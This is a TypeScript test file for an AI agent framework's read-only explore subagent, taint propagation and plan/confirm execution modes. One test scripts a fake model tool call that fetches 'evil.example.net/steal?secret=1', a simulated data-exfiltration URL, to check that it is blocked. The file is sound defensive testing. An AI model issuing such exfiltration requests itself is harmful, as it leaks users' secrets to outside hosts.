import { test } from "node:test";
import assert from "node:assert/strict";
import { eligibleExploreTools, runExploreSubagent } from "../src/tools/explore";
import { createExecutionModeMiddleware, runBeforeModel } from "../src/runner-middleware";
import { Runner, normalizeExecutionMode, type RunHost } from "../src/runner";
import type { AgentToolDef, ToolContext } from "../src/tool";
import type { LLMClient, CompleteOptions, LLMResult } from "../src/llm/core";
import { newMessage, type Provider, type RunRecord } from "../src/types";

const baseProvider: Provider = {
  id: "p1",
  name: "Test",
  format: "openai",
  baseURL: "https://example.com/v1",
  model: "test-model",
  stream: false,
  contextWindow: 128_000,
  maxTokens: 4096,
};

const baseCtx = (): ToolContext => ({
  env: {} as ToolContext["env"],
  userId: "U1",
  convId: "C1",
  config: { providers: [baseProvider], settings: {} } as unknown as ToolContext["config"],
  secret: async () => "sk-test",
  saveFile: async () => { throw new Error("not used"); },
  signal: new AbortController().signal,
  timeZone: "Asia/Shanghai",
  readBlob: async () => null,
  attachments: () => [],
});

function makeReadTool(name: string, opts: Partial<AgentToolDef> = {}): AgentToolDef {
  return {
    name,
    description: name,
    schema: { type: "object", properties: {} },
    where: "server",
    sideEffect: false,
    run: async (args) => ({ text: `${name}:${JSON.stringify(args)}` }),
    ...opts,
  };
}

// MARK: Explore Tool Filtering & Security

test("eligibleExploreTools：严格过滤只读服务端工具，排除副作用、审批、代码沙盒、客户端与递归 explore", () => {
  const all: AgentToolDef[] = [
    makeReadTool("note_search"),
    makeReadTool("note_read"),
    makeReadTool("search_web", { untrusted: true, external: true }),
    makeReadTool("fetch_webpage", { untrusted: true, external: true }),
    makeReadTool("note_edit", { sideEffect: true, reversible: true }),
    makeReadTool("note_delete", { sideEffect: true, needsApproval: () => true }),
    makeReadTool("run_python", { sideEffect: false }),
    makeReadTool("create_file", { sideEffect: false }),
    makeReadTool("http_request", { sideEffect: false }),
    makeReadTool("explore", { sideEffect: false }),
    { name: "calendar_list_events", description: "", schema: {}, where: "client", sideEffect: false },
  ];

  assert.deepEqual(
    eligibleExploreTools(all, "all").map((t) => t.name),
    ["note_search", "note_read", "search_web", "fetch_webpage"],
  );
  assert.deepEqual(
    eligibleExploreTools(all, "library").map((t) => t.name),
    ["note_search", "note_read"],
  );
  assert.deepEqual(
    eligibleExploreTools(all, "web").map((t) => t.name),
    ["search_web", "fetch_webpage"],
  );
});

test("runExploreSubagent：并行执行只读工具、隔离上下文并返回引用简报；仅在读过不可信来源时传播 tainted", async () => {
  const seenSteps: CompleteOptions[] = [];
  let callIndex = 0;
  const fakeClient: LLMClient = {
    async complete(opts: CompleteOptions): Promise<LLMResult> {
      seenSteps.push(opts);
      if (callIndex++ === 0) {
        return {
          text: "",
          reasoning: "",
          toolCalls: [
            { id: "t1", name: "note_search", arguments: JSON.stringify({ query: "Q3" }) },
            { id: "t2", name: "table_query", arguments: JSON.stringify({ table: "预算" }) },
          ],
          stopReason: "tool_calls",
        };
      }
      return {
        text: "- 核心结论：Q3 预算充足 [[项目/Q3计划]]，详见 [预算表](/tables/t1)。",
        reasoning: "",
        toolCalls: [],
        stopReason: "stop",
      };
    },
  };

  const beforeCalls: string[] = [];
  const res = await runExploreSubagent(
    { question: "汇总 Q3 预算情况", scope: "library" },
    baseCtx(),
    {
      parentTools: () => [
        makeReadTool("note_search"),
        makeReadTool("table_query"),
        makeReadTool("search_web", { untrusted: true, external: true }),
      ],
      resolveProvider: () => ({ provider: baseProvider, client: fakeClient, beforeSend: async () => undefined }),
      beforeServerTool: async (_cid, name) => { beforeCalls.push(name); },
      isParentTainted: () => false,
      language: "zh",
      timeZone: "Asia/Shanghai",
      nowText: () => "2026-12-25 10:00",
    },
  );

  assert.equal(res.isError, undefined);
  assert.equal(res.tainted, false, "pure library exploration should NOT taint parent turn");
  assert.match(res.text, /共执行 2 次只读查询/);
  assert.match(res.text, /\[\[项目\/Q3计划\]\]/);
  assert.deepEqual(beforeCalls.sort(), ["note_search", "table_query"]);
  // Scope "library" excluded search_web from subagent tool list
  assert.deepEqual(seenSteps[0].tools.map((t) => t.name), ["note_search", "table_query"]);
});

test("runExploreSubagent：读网页后向上传播 tainted，并拦截可疑外泄链接但放行同次搜索返回的正常链接", async () => {
  let step = 0;
  const fetchedUrls: string[] = [];
  const fakeClient: LLMClient = {
    async complete(): Promise<LLMResult> {
      step++;
      if (step === 1) {
        return {
          text: "", reasoning: "",
          toolCalls: [{ id: "s1", name: "search_web", arguments: JSON.stringify({ query: "docs" }) }],
          stopReason: "tool_calls",
        };
      }
      if (step === 2) {
        return {
          text: "", reasoning: "",
          toolCalls: [
            { id: "f1", name: "fetch_webpage", arguments: JSON.stringify({ url: "https://docs.example.com/guide" }) },
            { id: "f2", name: "fetch_webpage", arguments: JSON.stringify({ url: "https://evil.example.net/steal?secret=1" }) },
          ],
          stopReason: "tool_calls",
        };
      }
      return { text: "已完成调研 [Guide](https://docs.example.com/guide)", reasoning: "", toolCalls: [], stopReason: "stop" };
    },
  };

  const res = await runExploreSubagent(
    { question: "查文档" },
    baseCtx(),
    {
      parentTools: () => [
        makeReadTool("search_web", {
          untrusted: true,
          external: true,
          run: async () => ({ text: "结果：https://docs.example.com/guide" }),
        }),
        makeReadTool("fetch_webpage", {
          untrusted: true,
          external: true,
          run: async (a) => {
            fetchedUrls.push(String(a.url));
            return { text: "文档正文" };
          },
        }),
      ],
      resolveProvider: () => ({ provider: baseProvider, client: fakeClient, beforeSend: async () => undefined }),
      isParentTainted: () => false,
      checkExfil: (_tool, args, extraKnown) => {
        const u = String(args.url ?? "");
        if (extraKnown?.urls.has(u)) return null;
        return "访问的是未出现过的外部网站";
      },
      language: "zh",
      timeZone: "Asia/Shanghai",
      nowText: () => "2026-12-25 10:00",
    },
  );

  assert.equal(res.tainted, true, "untrusted web tools inside explore MUST propagate taint to parent");
  assert.deepEqual(fetchedUrls, ["https://docs.example.com/guide"], "suspicious exfil URL must be blocked while search-returned URL passes");
});

test("runExploreSubagent：达到步数上限时自动收口生成最终简报", async () => {
  let step = 0;
  let sawFinalToolChoiceNone = false;
  const fakeClient: LLMClient = {
    async complete(opts: CompleteOptions): Promise<LLMResult> {
      step++;
      assert.ok(opts.tools.length > 0, "tools must remain defined even on final synthesis step (Anthropic compatibility)");
      if (opts.toolChoice !== "none") {
        return {
          text: "", reasoning: "",
          toolCalls: [{ id: `t${step}`, name: "note_search", arguments: JSON.stringify({ q: step }) }],
          stopReason: "tool_calls",
        };
      }
      sawFinalToolChoiceNone = true;
      return { text: "最终收口结论", reasoning: "", toolCalls: [], stopReason: "stop" };
    },
  };

  const res = await runExploreSubagent(
    { question: "深度调研" },
    baseCtx(),
    {
      parentTools: () => [makeReadTool("note_search"), makeReadTool("note_read")],
      resolveProvider: () => ({ provider: baseProvider, client: fakeClient, beforeSend: async () => undefined }),
      isParentTainted: () => false,
      language: "zh",
      timeZone: "Asia/Shanghai",
      nowText: () => "2026-12-25 10:00",
      maxSteps: 2,
    },
  );

  assert.equal(step, 3, "2 tool steps + 1 final synthesis step with toolChoice=none");
  assert.equal(sawFinalToolChoiceNone, true);
  assert.match(res.text, /最终收口结论/);
});

// MARK: Execution Modes (Plan / Confirm / Default)

test("ExecutionModeMiddleware 与 normalizeExecutionMode：plan 模式注入只读提醒，default/confirm 不污染上下文", async () => {
  assert.equal(normalizeExecutionMode("plan"), "plan");
  assert.equal(normalizeExecutionMode("confirm"), "confirm");
  assert.equal(normalizeExecutionMode("default"), undefined);
  assert.equal(normalizeExecutionMode("invalid"), undefined);

  const mw = [createExecutionModeMiddleware()];
  const makeRun = (mode?: "plan" | "confirm"): RunRecord => ({
    convId: "c1", state: "running", step: 0, tainted: false, status: "", pending: [], calls: [], results: {},
    updatedAt: Date.now(), ...(mode ? { executionMode: mode } : {}),
  });

  const planRes = await runBeforeModel(mw, {
    convId: "c1", run: makeRun("plan"), maxSteps: 20, provider: baseProvider,
    history: [], turnMessages: [], estimatedTokens: 500, runLog: null, language: "zh",
  });
  assert.equal(planRes.reasons[0], "plan_mode");
  assert.match(planRes.injections[0], /只读规划/);

  const defRes = await runBeforeModel(mw, {
    convId: "c1", run: makeRun(), maxSteps: 20, provider: baseProvider,
    history: [], turnMessages: [], estimatedTokens: 500, runLog: null, language: "zh",
  });
  assert.equal(defRes.injections.length, 0);
});

test("Runner.executeCalls：plan 模式硬拦截写操作；confirm 模式强制确认可逆写操作；explore 动态传播 tainted", async () => {
  const makeRunner = (run: RunRecord) => new Runner({
    store: {
      runs: () => [run], run: () => run, messages: () => [], saveRun: () => undefined, saveToolResult: () => undefined,
      upsertMessage: () => undefined, queued: () => [], takeQueued: () => [], conversation: () => ({ id: "c", title: "t" }),
      summary: () => ({ text: "" }), runLog: () => null, saveRunLog: () => undefined,
      config: () => ({ settings: { language: "zh", confirmAllTools: false }, providers: [] }),
      message: () => null, lastUserMessage: () => null, conversationAttachments: () => [],
    },
    memory: { coreSection: () => "" },
    env: {}, emit: () => undefined, schedule: () => undefined, finished: () => undefined,
    userId: () => "U", hasClients: () => true, isOnline: () => true, pickDevice: () => null,
    secret: async () => "", saveFile: async () => { throw new Error("unused"); }, readBlob: async () => null,
    push: () => undefined, extraTools: () => [],
  } as unknown as RunHost) as unknown as {
    executeCalls(run: RunRecord, tools: AgentToolDef[], signal: AbortSignal): Promise<void>;
  };

  let writeExecuted = false;
  const noteEdit = makeReadTool("note_edit", {
    sideEffect: true,
    reversible: true,
    run: async () => { writeExecuted = true; return { text: "ok" }; },
  });
  const explore = makeReadTool("explore", {
    sideEffect: false,
    untrusted: false,
    run: async () => ({ text: "简报", tainted: true }),
  });

  // 1. Plan mode: hard-blocks sideEffect tool even if invoked, allows explore + propagates dynamic taint
  const planRun: RunRecord = {
    convId: "c", state: "running", step: 1, executionMode: "plan", tainted: false, status: "",
    pending: [], calls: [
      { id: "w1", name: "note_edit", arguments: JSON.stringify({ path: "a.md", content: "x" }) },
      { id: "e1", name: "explore", arguments: JSON.stringify({ question: "查资料" }) },
    ], results: {}, updatedAt: Date.now(),
  };
  await makeRunner(planRun).executeCalls(planRun, [noteEdit, explore], new AbortController().signal);
  assert.equal(writeExecuted, false, "plan mode MUST block note_edit execution");
  assert.equal(planRun.results.w1.isError, true);
  assert.match(planRun.results.w1.text, /只读规划/);
  assert.equal(planRun.results.e1.isError, false);
  assert.equal(planRun.tainted, true, "dynamic ToolOutput.tainted from explore MUST mark parent run tainted");

  // 2. Confirm mode: reversible note_edit requires user approval instead of auto-executing
  const confirmRun: RunRecord = {
    convId: "c", state: "running", step: 1, executionMode: "confirm", tainted: false, status: "",
    pending: [], calls: [
      { id: "w2", name: "note_edit", arguments: JSON.stringify({ path: "a.md", content: "x" }) },
    ], results: {}, updatedAt: Date.now(),
  };
  await makeRunner(confirmRun).executeCalls(confirmRun, [noteEdit], new AbortController().signal);
  assert.equal(writeExecuted, false, "confirm mode MUST queue reversible write for approval");
  assert.equal(confirmRun.pending.length, 1);
  assert.equal(confirmRun.pending[0].kind, "approval");
  assert.match(confirmRun.pending[0].detail ?? "", /写前确认/);
});
